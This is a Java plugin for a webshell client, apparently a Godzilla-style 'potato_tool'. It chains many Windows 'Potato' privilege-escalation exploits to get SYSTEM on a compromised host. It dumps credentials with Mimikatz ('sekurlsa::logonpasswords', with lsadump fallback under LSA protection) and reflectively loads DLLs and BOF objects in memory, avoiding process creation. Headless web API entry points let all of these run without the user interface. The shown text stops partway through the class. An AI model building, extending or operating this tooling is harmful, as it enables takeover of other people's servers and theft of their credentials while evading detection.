package shells.plugins.csharp;

import core.Encoding;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Dimension;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.GridBagConstraints;
import java.awt.GridBagLayout;
import java.awt.Insets;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.io.InputStream;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Locale;
import java.util.Set;
import java.util.UUID;
import javax.swing.BorderFactory;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import javax.swing.JTabbedPane;
import javax.swing.JTextField;
import javax.swing.SwingUtilities;
import javax.swing.border.EmptyBorder;
import org.fife.ui.rtextarea.RTextScrollPane;
import shells.plugins.generic.PayloadArch;
import shells.plugins.generic.ShellcodeLoader;
import util.Log;
import util.automaticBindClick;
import util.functions;
import util.http.ReqParameter;

/**
 * potato_tool：把 PetitPotam / 柠檬(Lemon) / EfsPotato / BadPotato / SweetPotato /
 * DeadPotato / SigmaPotato / SharpEfsPotato / PrintSpoofer / JuicyPotatoNG / CoercedPotato
 * 合并到一个入口，UI 与 TH_TOOLS 的「提权命令」页一致：
 *   一个方式下拉框 + 一个命令行 + 一个执行按钮 + 一个大输出区。
 *
 * Mimikatz 放在同一个选项卡面板的第二个页里，同样是一行参数 + 一个执行按钮 + 输出区。
 *
 * 提权成功（且确实起得了进程）后：
 *   1) 主面板切到 ShellcodeLoader 的选项卡；
 *   2) 设置 frame 里 内存加载 插件的 childLoder = this；
 *   3) 把成功模块写进 TH_TOOLS 全局标记，后续 Mimikatz 等 runPe2 也走同一模块。
 */
@PluginAnnotation(
        payloadName = "CSharpDynamicPayload",
        Name = "potato_tool",
        DisplayName = "potato_tool"
)
public class PotatoTool extends shells.plugins.generic.ShellcodeLoader {
    private static final String AUTO = "自动尝试";
    private static final String PETIT = "PetitPotam";
    private static final String LEMON = "柠檬";
    private static final String EFS = "EfsPotato";
    private static final String BAD = "BadPotato";
    private static final String SWEET = "SweetPotato";
    private static final String DEAD = "DeadPotato";
    private static final String GOD = "GodPotato";
    private static final String SIGMA = "SigmaPotato";
    private static final String SHARPEFS = "SharpEfsPotato";
    private static final String PRINTS = "PrintSpoofer";
    private static final String JUICYNG = "JuicyPotatoNG";
    private static final String COERCED = "CoercedPotato";

    private static final String DEFAULT_CLSID = "4991D34B-80A1-4291-83B6-3328366B9097";
    private static final Color COLOR_RUN = new Color(0x2D7FF9);
    private static final Color COLOR_MUTED = new Color(0x6B7280);
    private static final Color COLOR_OK = new Color(0x16A34A);
    private static final Color COLOR_ERR = new Color(0xDC2626);

    private final JPanel mainPanel = new JPanel(new BorderLayout());
    private final JPanel contentPanel = new JPanel(new BorderLayout(0, 6));
    private final JTabbedPane tabbedPane = new JTabbedPane();

    // ---- 提权命令页 (与 TH_TOOLS 提权命令页同构) ----
    private final JPanel elevateTab = new JPanel(new BorderLayout(0, 6));
    private final JPanel formPanel = new JPanel(new GridBagLayout());
    // DeadPotato / SigmaPotato 走 RPCSS-DCOM，Win10/2016+ 比经典 SweetPotato 更常用；
    // SharpEfsPotato 是 EfsRpc 的 .NET 版，和 EfsPotato 互补（不同 rpc 接口/命名管道）。
    private final JComboBox typeComboBox = new JComboBox(new Object[]{AUTO, EFS, DEAD, GOD, SIGMA, SHARPEFS, PRINTS, JUICYNG, COERCED, PETIT, BAD, SWEET, LEMON});
    private final JTextField commandTextField = new JTextField("cmd /c whoami");
    private final JComboBox pipeComboBox = new JComboBox(new Object[]{"lsarpc", "efsrpc", "samr", "lsass", "netlogon"});
    private final JComboBox methodComboBox = new JComboBox(new Object[]{"EfsRpcOpenFileRaw", "EfsRpcEncryptFileSrv"});
    private final JTextField clsidTextField = new JTextField(DEFAULT_CLSID);
    private final JPanel advancedPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 0));
    private final JButton runButton = new JButton("执行");
    private final RTextArea resultTextArea = new RTextArea();

    // ---- Mimikatz 页 ----
    //   进程内 —— GodPotato 拿 SYSTEM 令牌 + SetThreadToken + 反射映射 powerkatz.dll，
    //             同请求同线程完成，零 CreateProcess；
    //   起进程 —— 原有 runPe2 路径（TH_TOOLS 已提权时注入 SYSTEM 宿主进程）。
    private static final String MZK_INPROC = "进程内反射 (零进程)";
    private static final String MZK_SPAWN = "起进程注入 (宿主进程)";
    private final JPanel mimikatzTab = new JPanel(new BorderLayout(0, 6));
    private final JPanel mimikatzFormPanel = new JPanel(new GridBagLayout());
    private final JTextField mimikatzCommandTextField = new JTextField("\"privilege::debug\" \"sekurlsa::logonpasswords\"");
    private final JComboBox mimikatzModeComboBox = new JComboBox(new Object[]{MZK_INPROC, MZK_SPAWN});
    // 进程内令牌通道：自动（GodPotato→EFS）已实测；其它通道可单独验证目标环境
    private static final String CH_AUTO = "自动 (GodPotato→EFS)";
    private static final String CH_EFS = "仅 SharpEfsPotato (EFSRPC)";
    private static final String CH_SPOOLER = "仅 Spooler (MS-RPRN)";
    private static final String CH_GOD = "仅 GodPotato";
    private static final String CH_PN = "仅 PrintNotify (DCOM)";
    private static final String CH_SWEET = "仅 SweetPotato (DCOM/BITS)";
    private final JComboBox inprocChannelComboBox = new JComboBox(
            new Object[]{CH_AUTO, CH_EFS, CH_SPOOLER, CH_PN, CH_SWEET, CH_GOD});
    private final JCheckBox lsaFallbackCheckBox = new JCheckBox("LSA 保护时回退 lsadump", true);
    private final JButton mimikatzButton = new JButton("执行");
    private final RTextArea mimikatzResultTextArea = new RTextArea();
    // ---- 反射 DLL 页 ----
    private final JPanel reflectTab = new JPanel(new BorderLayout(0, 6));
    private final JPanel reflectFormPanel = new JPanel(new GridBagLayout());
    private final JTextField dllPathTextField = new JTextField("");
    private final JComboBox reflectModeComboBox = new JComboBox(new Object[]{"原生手动映射 (DllMain/导出)", ".NET 反射加载 (Assembly.Load)"});
    private final JTextField exportTextField = new JTextField("");
    private final JTextField dllArgTextField = new JTextField("");
    private final JButton browseDllButton = new JButton("浏览...");
    private final JButton reflectButton = new JButton("加载");
    private final RTextArea reflectResultTextArea = new RTextArea();
    // ---- BOF 页 ----
    private static final String ENV_BOF_READY = "BOF_LOADER_READY";
    private final JPanel bofTab = new JPanel(new BorderLayout(0, 6));
    private final JPanel bofFormPanel = new JPanel(new GridBagLayout());
    private final JTextField bofPathTextField = new JTextField("");
    private final JTextField bofArgsTextField = new JTextField("");
    private final JButton browseBofButton = new JButton("浏览...");
    private final JButton initBofButton = new JButton("初始化 BOF 环境");
    private final JButton runBofButton = new JButton("执行 BOF");
    private final RTextArea bofResultTextArea = new RTextArea();
    private final JLabel mimikatzHintLabel = new JLabel(
            "进程内：目标端后台线程执行（GodPotato → SharpEfsPotato(EFSRPC×3) → Spooler 依次取 SYSTEM 令牌 → 映射 powerkatz.dll），零 CreateProcess");

    private final JLabel statusLabel = new JLabel("未提权");

    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;
    private static final String ENV_ACTIVE_TYPE = "POTATO_ACTIVE_TYPE";
    private String activeType;

    /** MCP/无 frame 下每次调用都是新插件实例，activeType 会丢，落到 shellEnv 里取。 */
    private String activeTypeOrEnv() {
        if (this.activeType != null && !this.activeType.isEmpty()) {
            return this.activeType;
        }
        try {
            return this.shellEntity.getEnv(ENV_ACTIVE_TYPE, null);
        } catch (Throwable t) {
            return null;
        }
    }
    private final Set loadedModules = new HashSet();

    public PotatoTool() {
        this.mainPanel.setBorder(new EmptyBorder(8, 10, 8, 10));

        this.typeComboBox.setPreferredSize(new Dimension(150, 28));
        this.typeComboBox.setToolTipText("自动尝试：EfsPotato → DeadPotato → GodPotato → SigmaPotato → SharpEfsPotato → PrintSpoofer → JuicyPotatoNG → CoercedPotato → PetitPotam → BadPotato → SweetPotato → 柠檬，成功即停");
        this.commandTextField.setPreferredSize(new Dimension(320, 28));
        this.commandTextField.setToolTipText("提权后以 SYSTEM 执行的命令，默认 cmd /c whoami");
        this.pipeComboBox.setPreferredSize(new Dimension(110, 26));
        this.methodComboBox.setPreferredSize(new Dimension(170, 26));
        this.clsidTextField.setPreferredSize(new Dimension(330, 26));

        this.runButton.setPreferredSize(new Dimension(92, 30));
        this.runButton.setFont(this.runButton.getFont().deriveFont(Font.BOLD, 13.0F));
        this.runButton.setForeground(Color.WHITE);
        this.runButton.setBackground(COLOR_RUN);
        this.runButton.setOpaque(true);
        this.runButton.setFocusPainted(false);
        this.runButton.setToolTipText("执行所选提权方式");

        this.resultTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        this.resultTextArea.setEditable(false);

        GridBagConstraints c = new GridBagConstraints();
        c.insets = new Insets(3, 3, 3, 3);
        c.gridy = 0;
        c.fill = GridBagConstraints.HORIZONTAL;

        c.gridx = 0;
        c.weightx = 0;
        this.formPanel.add(mutedLabel("提权方式"), c);
        c.gridx = 1;
        this.formPanel.add(this.typeComboBox, c);
        c.gridx = 2;
        this.formPanel.add(mutedLabel("命令"), c);
        c.gridx = 3;
        c.weightx = 1;
        this.formPanel.add(this.commandTextField, c);
        c.gridx = 4;
        c.weightx = 0;
        this.formPanel.add(this.runButton, c);

        this.advancedPanel.setBorder(new EmptyBorder(2, 3, 2, 3));

        JPanel elevateNorth = new JPanel(new BorderLayout(0, 4));
        elevateNorth.add(this.formPanel, BorderLayout.NORTH);
        elevateNorth.add(this.advancedPanel, BorderLayout.CENTER);
        this.elevateTab.add(elevateNorth, BorderLayout.NORTH);
        RTextScrollPane elevateScroll = new RTextScrollPane(this.resultTextArea);
        elevateScroll.setBorder(BorderFactory.createTitledBorder(" 输出 "));
        this.elevateTab.add(elevateScroll, BorderLayout.CENTER);

        // ---- Mimikatz 页：一行参数 + 输出区 ----
        this.mimikatzCommandTextField.setPreferredSize(new Dimension(380, 28));
        this.mimikatzCommandTextField.setToolTipText(
                "mimikatz 命令，多条用引号分隔：\"privilege::debug\" \"sekurlsa::logonpasswords\"");
        this.mimikatzModeComboBox.setPreferredSize(new Dimension(190, 28));
        this.mimikatzModeComboBox.setToolTipText(
                "进程内反射：GodPotato / SharpEfsPotato(EFSRPC) / Spooler 取 SYSTEM 令牌后 SetThreadToken + 反射加载 powerkatz.dll，零 CreateProcess；"
                        + "起进程注入：原有 runPe2 路径，需要先提权并接入 potato 宿主进程");
        this.inprocChannelComboBox.setPreferredSize(new Dimension(210, 28));
        this.inprocChannelComboBox.setToolTipText(
                "进程内取 SYSTEM 令牌的通道：自动=GodPotato 失败后走 EFSRPC；也可强制单通道排障");
        this.mimikatzButton.setPreferredSize(new Dimension(92, 30));
        this.mimikatzButton.setFont(this.mimikatzButton.getFont().deriveFont(Font.BOLD, 13.0F));
        this.mimikatzButton.setForeground(Color.WHITE);
        this.mimikatzButton.setBackground(COLOR_OK);
        this.mimikatzButton.setOpaque(true);
        this.mimikatzButton.setFocusPainted(false);
        this.mimikatzButton.setToolTipText("按所选方式执行 mimikatz");

        GridBagConstraints mc = new GridBagConstraints();
        mc.insets = new Insets(3, 3, 3, 3);
        mc.gridy = 0;
        mc.fill = GridBagConstraints.HORIZONTAL;
        mc.gridx = 0;
        mc.weightx = 0;
        this.mimikatzFormPanel.add(mutedLabel("执行方式"), mc);
        mc.gridx = 1;
        this.mimikatzFormPanel.add(this.mimikatzModeComboBox, mc);
        mc.gridx = 2;
        this.mimikatzFormPanel.add(mutedLabel("参数"), mc);
        mc.gridx = 3;
        mc.weightx = 1;
        this.mimikatzFormPanel.add(this.mimikatzCommandTextField, mc);
        mc.gridx = 4;
        mc.weightx = 0;
        this.mimikatzFormPanel.add(this.mimikatzButton, mc);

        mc.gridy = 1;
        mc.gridx = 0;
        mc.weightx = 0;
        this.mimikatzFormPanel.add(mutedLabel("令牌通道"), mc);
        mc.gridx = 1;
        mc.gridwidth = 2;
        this.mimikatzFormPanel.add(this.inprocChannelComboBox, mc);
        mc.gridwidth = 1;
        mc.gridx = 3;
        mc.weightx = 0;
        this.lsaFallbackCheckBox.setToolTipText("检测到 RunAsPPL/Credential Guard 时，sekurlsa 被拒会自动追加 lsadump::sam/cache/secrets");
        this.mimikatzFormPanel.add(this.lsaFallbackCheckBox, mc);

        this.mimikatzHintLabel.setForeground(COLOR_MUTED);
        JPanel mimikatzNorth = new JPanel(new BorderLayout(0, 2));
        mimikatzNorth.add(this.mimikatzFormPanel, BorderLayout.NORTH);
        mimikatzNorth.add(this.mimikatzHintLabel, BorderLayout.CENTER);
        this.mimikatzTab.add(mimikatzNorth, BorderLayout.NORTH);
        this.mimikatzResultTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        this.mimikatzResultTextArea.setEditable(false);
        RTextScrollPane mimikatzScroll = new RTextScrollPane(this.mimikatzResultTextArea);
        mimikatzScroll.setBorder(BorderFactory.createTitledBorder(" 输出 "));
        this.mimikatzTab.add(mimikatzScroll, BorderLayout.CENTER);

        this.tabbedPane.addTab("提权命令", this.elevateTab);
        this.tabbedPane.addTab("Mimikatz 凭据", this.mimikatzTab);

        // ---- 反射 DLL 页：本地 DLL -> mem:// -> 目标进程内反射加载 ----
        this.dllPathTextField.setPreferredSize(new Dimension(330, 28));
        this.dllPathTextField.setToolTipText("本地 DLL 路径（.dll / .NET 程序集）");
        this.reflectModeComboBox.setPreferredSize(new Dimension(230, 28));
        this.exportTextField.setPreferredSize(new Dimension(220, 28));
        this.exportTextField.setToolTipText("原生：导出名（可空=仅 DllMain）；.NET：命名空间.类型.方法（可空=入口点）");
        this.dllArgTextField.setPreferredSize(new Dimension(200, 28));
        this.dllArgTextField.setToolTipText("传给导出/方法的一个字符串参数（可空）");
        this.reflectButton.setPreferredSize(new Dimension(92, 30));
        this.reflectButton.setFont(this.reflectButton.getFont().deriveFont(Font.BOLD, 13.0F));
        this.reflectButton.setForeground(Color.WHITE);
        this.reflectButton.setBackground(COLOR_RUN);
        this.reflectButton.setOpaque(true);
        this.reflectButton.setFocusPainted(false);
        this.reflectResultTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        this.reflectResultTextArea.setEditable(false);
        this.browseDllButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                javax.swing.JFileChooser fc = new javax.swing.JFileChooser();
                if (fc.showOpenDialog(reflectTab) == javax.swing.JFileChooser.APPROVE_OPTION) {
                    dllPathTextField.setText(fc.getSelectedFile().getAbsolutePath());
                }
            }
        });

        GridBagConstraints rc = new GridBagConstraints();
        rc.insets = new Insets(3, 3, 3, 3);
        rc.gridy = 0;
        rc.fill = GridBagConstraints.HORIZONTAL;
        rc.gridx = 0;
        rc.weightx = 0;
        this.reflectFormPanel.add(mutedLabel("本地 DLL"), rc);
        rc.gridx = 1;
        rc.weightx = 1;
        this.reflectFormPanel.add(this.dllPathTextField, rc);
        rc.gridx = 2;
        rc.weightx = 0;
        this.reflectFormPanel.add(this.browseDllButton, rc);
        rc.gridy = 1;
        rc.gridx = 0;
        this.reflectFormPanel.add(mutedLabel("方式"), rc);
        rc.gridx = 1;
        this.reflectFormPanel.add(this.reflectModeComboBox, rc);
        rc.gridy = 2;
        rc.gridx = 0;
        this.reflectFormPanel.add(mutedLabel("导出"), rc);
        rc.gridx = 1;
        rc.weightx = 1;
        this.reflectFormPanel.add(this.exportTextField, rc);
        rc.gridx = 2;
        rc.weightx = 0;
        this.reflectFormPanel.add(mutedLabel("参数"), rc);
        rc.gridx = 3;
        this.reflectFormPanel.add(this.dllArgTextField, rc);
        rc.gridx = 4;
        this.reflectFormPanel.add(this.reflectButton, rc);

        JPanel reflectNorth = new JPanel(new BorderLayout(0, 2));
        reflectNorth.add(this.reflectFormPanel, BorderLayout.NORTH);
        JLabel reflectHint = new JLabel("原生：PE 手工映射 + DllMain + 可选导出；.NET：Assembly.Load + 入口点/静态方法，控制台输出回显");
        reflectHint.setForeground(COLOR_MUTED);
        reflectNorth.add(reflectHint, BorderLayout.CENTER);
        this.reflectTab.add(reflectNorth, BorderLayout.NORTH);
        RTextScrollPane reflectScroll = new RTextScrollPane(this.reflectResultTextArea);
        reflectScroll.setBorder(BorderFactory.createTitledBorder(" 输出 "));
        this.reflectTab.add(reflectScroll, BorderLayout.CENTER);
        this.tabbedPane.addTab("反射 DLL", this.reflectTab);

        // ---- BOF 页：按需 include BofLoader.dll，再传 .o 执行 ----
        this.bofPathTextField.setPreferredSize(new Dimension(330, 28));
        this.bofPathTextField.setToolTipText("本地 BOF (.o, x64 COFF)");
        this.bofArgsTextField.setPreferredSize(new Dimension(260, 28));
        this.bofArgsTextField.setToolTipText("参数：普通字符串自动打包；也可 b64:xxx / hex:xxx / raw:xxx");
        this.initBofButton.setPreferredSize(new Dimension(150, 30));
        this.runBofButton.setPreferredSize(new Dimension(100, 30));
        this.runBofButton.setFont(this.runBofButton.getFont().deriveFont(Font.BOLD, 13.0F));
        this.runBofButton.setForeground(Color.WHITE);
        this.runBofButton.setBackground(COLOR_RUN);
        this.runBofButton.setOpaque(true);
        this.runBofButton.setFocusPainted(false);
        this.bofResultTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        this.bofResultTextArea.setEditable(false);
        this.browseBofButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                javax.swing.JFileChooser fc = new javax.swing.JFileChooser();
                if (fc.showOpenDialog(bofTab) == javax.swing.JFileChooser.APPROVE_OPTION) {
                    bofPathTextField.setText(fc.getSelectedFile().getAbsolutePath());
                }
            }
        });

        GridBagConstraints bc = new GridBagConstraints();
        bc.insets = new Insets(3, 3, 3, 3);
        bc.gridy = 0;
        bc.fill = GridBagConstraints.HORIZONTAL;
        bc.gridx = 0;
        bc.weightx = 0;
        this.bofFormPanel.add(mutedLabel("BOF 文件"), bc);
        bc.gridx = 1;
        bc.weightx = 1;
        this.bofFormPanel.add(this.bofPathTextField, bc);
        bc.gridx = 2;
        bc.weightx = 0;
        this.bofFormPanel.add(this.browseBofButton, bc);
        bc.gridy = 1;
        bc.gridx = 0;
        this.bofFormPanel.add(mutedLabel("参数"), bc);
        bc.gridx = 1;
        bc.weightx = 1;
        this.bofFormPanel.add(this.bofArgsTextField, bc);
        bc.gridx = 2;
        bc.weightx = 0;
        this.bofFormPanel.add(this.initBofButton, bc);
        bc.gridx = 3;
        this.bofFormPanel.add(this.runBofButton, bc);

        JPanel bofNorth = new JPanel(new BorderLayout(0, 2));
        bofNorth.add(this.bofFormPanel, BorderLayout.NORTH);
        JLabel bofHint = new JLabel("按需加载：首次执行前自动 include BofLoader.dll；参数用 类型:值（s:/w:/i:/h:/b:，空格分隔，可引号；也支持 b64:/hex:/raw: 直通）");
        bofHint.setForeground(COLOR_MUTED);
        bofNorth.add(bofHint, BorderLayout.CENTER);
        this.bofTab.add(bofNorth, BorderLayout.NORTH);
        RTextScrollPane bofScroll = new RTextScrollPane(this.bofResultTextArea);
        bofScroll.setBorder(BorderFactory.createTitledBorder(" 输出 "));
        this.bofTab.add(bofScroll, BorderLayout.CENTER);
        this.tabbedPane.addTab("BOF", this.bofTab);
        this.tabbedPane.setBorder(BorderFactory.createTitledBorder(" Elevate "));

        JPanel statusBar = new JPanel(new FlowLayout(FlowLayout.LEFT, 2, 2));
        this.statusLabel.setForeground(COLOR_MUTED);
        statusBar.add(this.statusLabel);

        this.contentPanel.add(this.tabbedPane, BorderLayout.CENTER);
        this.contentPanel.add(statusBar, BorderLayout.SOUTH);
        this.mainPanel.add(this.contentPanel, BorderLayout.CENTER);

        this.mimikatzModeComboBox.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                updateMimikatzHint();
            }
        });
        this.typeComboBox.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                updateFields();
            }
        });
        updateFields();
        updateMimikatzHint();
    }

    private JLabel mutedLabel(String text) {
        JLabel label = new JLabel(text);
        label.setForeground(COLOR_MUTED);
        return label;
    }

    private void updateFields() {
        String type = String.valueOf(this.typeComboBox.getSelectedItem());
        boolean efs = EFS.equals(type) || AUTO.equals(type);
        boolean sweet = SWEET.equals(type) || AUTO.equals(type);
        this.advancedPanel.removeAll();
        if (efs) {
            this.advancedPanel.add(mutedLabel("Pipe"));
            this.advancedPanel.add(this.pipeComboBox);
            this.advancedPanel.add(mutedLabel("Method"));
            this.advancedPanel.add(this.methodComboBox);
        }
        if (sweet) {
            this.advancedPanel.add(mutedLabel(efs ? "   CLSID" : "CLSID"));
            this.advancedPanel.add(this.clsidTextField);
        }
        this.advancedPanel.setVisible(efs || sweet);
        this.advancedPanel.revalidate();
        this.advancedPanel.repaint();
    }

    private void updateMimikatzHint() {
        boolean inProc = MZK_INPROC.equals(String.valueOf(this.mimikatzModeComboBox.getSelectedItem()));
        this.mimikatzHintLabel.setText(inProc
                ? "进程内：目标端后台线程执行（GodPotato → SharpEfsPotato(EFSRPC×3) → Spooler 依次取 SYSTEM 令牌 → 映射 powerkatz.dll），零 CreateProcess"
                : "起进程：走 runPe2，先「提权命令」成功并接入宿主进程后输出才可回收");
    }

    private void setStatus(String text, Color color) {
        this.statusLabel.setText(text);
        this.statusLabel.setForeground(color);
    }

    private void runButtonClick(ActionEvent actionEvent) {
        String type = String.valueOf(this.typeComboBox.getSelectedItem());
        String cmd = this.commandTextField.getText() == null ? "" : this.commandTextField.getText().trim();
        this.resultTextArea.setText("");
        this.runButton.setEnabled(false);
        setStatus("执行中...", COLOR_MUTED);
        try {
            if (AUTO.equals(type)) {
                runAuto(cmd);
            } else {
                String out = runOne(type, cmd);
                this.resultTextArea.setText(out);
                handleResult(type, out);
            }
        } catch (Exception e) {
            Log.error(e);
            this.resultTextArea.append("\n[ERROR] " + e.getMessage());
            setStatus("执行失败", COLOR_ERR);
        } finally {
            this.runButton.setEnabled(true);
        }
    }

    private void runAuto(String cmd) {
        String[] order = new String[]{EFS, DEAD, GOD, SIGMA, SHARPEFS, PRINTS, JUICYNG, COERCED, PETIT, BAD, SWEET, LEMON};
        StringBuilder all = new StringBuilder();
        for (int i = 0; i < order.length; i++) {
            all.append("==== ").append(order[i]).append(" ====\n");
            this.resultTextArea.setText(all.toString());
            setStatus("自动尝试: " + order[i], COLOR_MUTED);
            String out;
            try {
                out = runOne(order[i], cmd);
            } catch (Exception e) {
                out = "[ERROR] " + e.getMessage();
            }
            all.append(out).append("\n\n");
            this.resultTextArea.setText(all.toString());
            if (isElevated(out)) {
                handleResult(order[i], out);
                return;
            }
        }
        setStatus("未提权 (全部方式失败)", COLOR_MUTED);
    }

    private volatile java.util.function.BiConsumer<Integer, String> headlessProgressSink;

    /** Headless Web API entry for Potato elevation without touching Swing controls. */
    public String execHeadless(String type, String cmd) throws Exception {
        return execHeadless(type, cmd, null, null, null, null);
    }

    /** Headless Web API entry for Potato elevation with incremental progress streaming. */
    public String execHeadless(String type, String cmd, java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        return execHeadless(type, cmd, null, null, null, progressSink);
    }

    /** Headless Web API entry for Potato elevation with Pipe / Method / CLSID controls. */
    public String execHeadless(String type, String cmd, String pipe, String method, String clsid,
                               java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        this.headlessProgressSink = progressSink;
        try {
            if (pipe != null && !pipe.trim().isEmpty()) {
                this.pipeComboBox.setSelectedItem(pipe.trim());
            }
            if (method != null && !method.trim().isEmpty()) {
                this.methodComboBox.setSelectedItem(method.trim());
            }
            if (clsid != null && !clsid.trim().isEmpty()) {
                this.clsidTextField.setText(clsid.trim());
            }
            String effectiveCmd = (cmd == null || cmd.trim().isEmpty()) ? "cmd /c whoami" : cmd.trim();
            if (type == null || type.trim().isEmpty() || AUTO.equals(type.trim())) {
                String[] order = new String[]{EFS, DEAD, GOD, SIGMA, SHARPEFS, PRINTS, JUICYNG, COERCED, PETIT, BAD, SWEET, LEMON};
                StringBuilder all = new StringBuilder();
                for (int i = 0; i < order.length; i++) {
                    if (Thread.currentThread().isInterrupted()) {
                        throw new InterruptedException("任务已取消");
                    }
                    String candidate = order[i];
                    all.append("==== ").append(candidate).append(" ====\n");
                    emitHeadlessProgress(15 + ((i * 75) / order.length), all.toString() + "[*] 正在尝试 " + candidate + " ...");
                    if (Thread.currentThread().isInterrupted()) {
                        throw new InterruptedException("任务已取消");
                    }
                    String out;
                    try {
                        out = runOne(candidate, effectiveCmd);
                    } catch (Exception e) {
                        out = "[ERROR] " + e.getMessage();
                    }
                    all.append(out).append("\n\n");
                    if (isElevated(out)) {
                        recordElevatedEnv(candidate);
                        return all.toString();
                    }
                }
                return all.toString();
            }
            String t = type.trim();
            emitHeadlessProgress(40, "[*] 正在执行 " + t + " ...");
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("任务已取消");
            }
            String out = runOne(t, effectiveCmd);
            if (isElevated(out)) {
                recordElevatedEnv(t);
            }
            return out;
        } finally {
            this.headlessProgressSink = null;
        }
    }

    /** Headless Web API entry for Reflective DLL loading (native or .NET). */
    public String runReflectDllHeadless(byte[] dll, boolean dotnet, String exportName, String arg,
                                        java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        if (dll == null || dll.length == 0) {
            throw new IllegalArgumentException("请上传本地 DLL 文件");
        }
        this.headlessProgressSink = progressSink;
        try {
            StringBuilder out = new StringBuilder();
            out.append("[*] 本地 DLL: ").append(dll.length).append(" 字节\n");
            emitHeadlessProgress(15, out.toString() + "[*] 正在加载 MimikatzInProc...");
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("任务已取消");
            }
            includeModule("MimikatzInProc.Run", "assets/MimikatzInProc.dll");
            int once = this.shellEntity.getOnceBigFileUploadByteNum();
            int chunk = once > 0 ? Math.min(once, PayloadArch.PE_UPLOAD_CHUNK_CAP) : PayloadArch.PE_UPLOAD_CHUNK_CAP;
            emitHeadlessProgress(40, out.toString() + "[*] 正在分片上传 DLL...");
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("任务已取消");
            }
            String memFile = uploadChunked(dll, chunk, "reflectdll");
            ReqParameter p = new ReqParameter();
            p.add("action", "loaddll");
            p.add("mode", dotnet ? "dotnet" : "native");
            p.add("export", exportName == null ? "" : exportName.trim());
            p.add("args", arg == null ? "" : arg.trim());
            p.add("memfile", memFile);
            emitHeadlessProgress(75, out.toString() + "[*] 正在目标进程执行加载 (" + (dotnet ? "dotnet" : "native") + ")...");
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("任务已取消");
            }
            byte[] ret = this.payload.evalFunc("MimikatzInProc.Run", "run", p);
            if (ret == null || ret.length == 0) {
                throw new IllegalStateException("目标端无响应");
            }
            out.append(decode(ret));
            return out.toString();
        } finally {
            this.headlessProgressSink = null;
        }
    }

    /** Headless Web API entry for BOF Loader init / run (.o COFF). */
    public String runBofHeadless(boolean initOnly, byte[] bof, String argsText,
                                 java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        this.headlessProgressSink = progressSink;
        try {
            if (initOnly) {
                emitHeadlessProgress(30, "[*] 正在初始化 BofLoader...");
                if (Thread.currentThread().isInterrupted()) {
                    throw new InterruptedException("任务已取消");
                }
                includeModule("BofLoader.Run", "assets/BofLoader.dll");
                ReqParameter p = new ReqParameter();
                p.add("probe", "1");
                byte[] ret = this.payload.evalFunc("BofLoader.Run", "run", p);
                String text = (ret == null || ret.length == 0) ? "(无响应)" : decode(ret);
                this.shellEntity.setEnv(ENV_BOF_READY, "1");
                return "[*] BofLoader 已 include 到目标进程\n" + text;
            }
            if (bof == null || bof.length == 0) {
                throw new IllegalArgumentException("请上传本地 BOF (.o) 文件");
            }
            StringBuilder out = new StringBuilder();
            out.append("[*] BOF: ").append(bof.length).append(" 字节\n");
            if (!bofReady()) {
                out.append("[*] 首次使用，自动初始化 BofLoader...\n");
                emitHeadlessProgress(20, out.toString());
                if (Thread.currentThread().isInterrupted()) {
                    throw new InterruptedException("任务已取消");
                }
                includeModule("BofLoader.Run", "assets/BofLoader.dll");
                ReqParameter probe = new ReqParameter();
                probe.add("probe", "1");
                this.payload.evalFunc("BofLoader.Run", "run", probe);
                this.shellEntity.setEnv(ENV_BOF_READY, "1");
            }
            ReqParameter p = new ReqParameter();
            p.add("action", "bof");
            final String memName;
            if (bof.length <= 262144) {
                memName = null;
                p.add("bof", bof);
            } else {
                int once = this.shellEntity.getOnceBigFileUploadByteNum();
                int chunk = once > 0 ? Math.min(once, PayloadArch.PE_UPLOAD_CHUNK_CAP) : PayloadArch.PE_UPLOAD_CHUNK_CAP;
                emitHeadlessProgress(45, out.toString() + "[*] 正在分片上传 BOF...");
                if (Thread.currentThread().isInterrupted()) {
                    throw new InterruptedException("任务已取消");
                }
                memName = uploadChunked(bof, chunk, "bof");
                p.add("memfile", memName);
            }
            p.add("args", packBofArgsText(argsText == null ? "" : argsText.trim()));
            emitHeadlessProgress(70, out.toString() + "[*] 正在执行 BOF...");
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("任务已取消");
            }
            byte[] ret = this.payload.evalFunc("BofLoader.Run", "run", p);
            String text = decode(ret);
            if (text.trim().isEmpty() || text.contains("adapter is absent")) {
                out.append("[*] BofLoader 未加载，自动重新 include\n");
                includeModule("BofLoader.Run", "assets/BofLoader.dll");
                this.shellEntity.setEnv(ENV_BOF_READY, "1");
                if (memName != null) {
                    p.add("memfile", memName);
                } else {
                    p.add("bof", bof);
                }
                ret = this.payload.evalFunc("BofLoader.Run", "run", p);
                text = decode(ret);
                if (text.trim().isEmpty()) {
                    throw new IllegalStateException("重新 include 后仍无响应");
                }
            }
            out.append(text);
            return out.toString();
        } finally {
            this.headlessProgressSink = null;
        }
    }

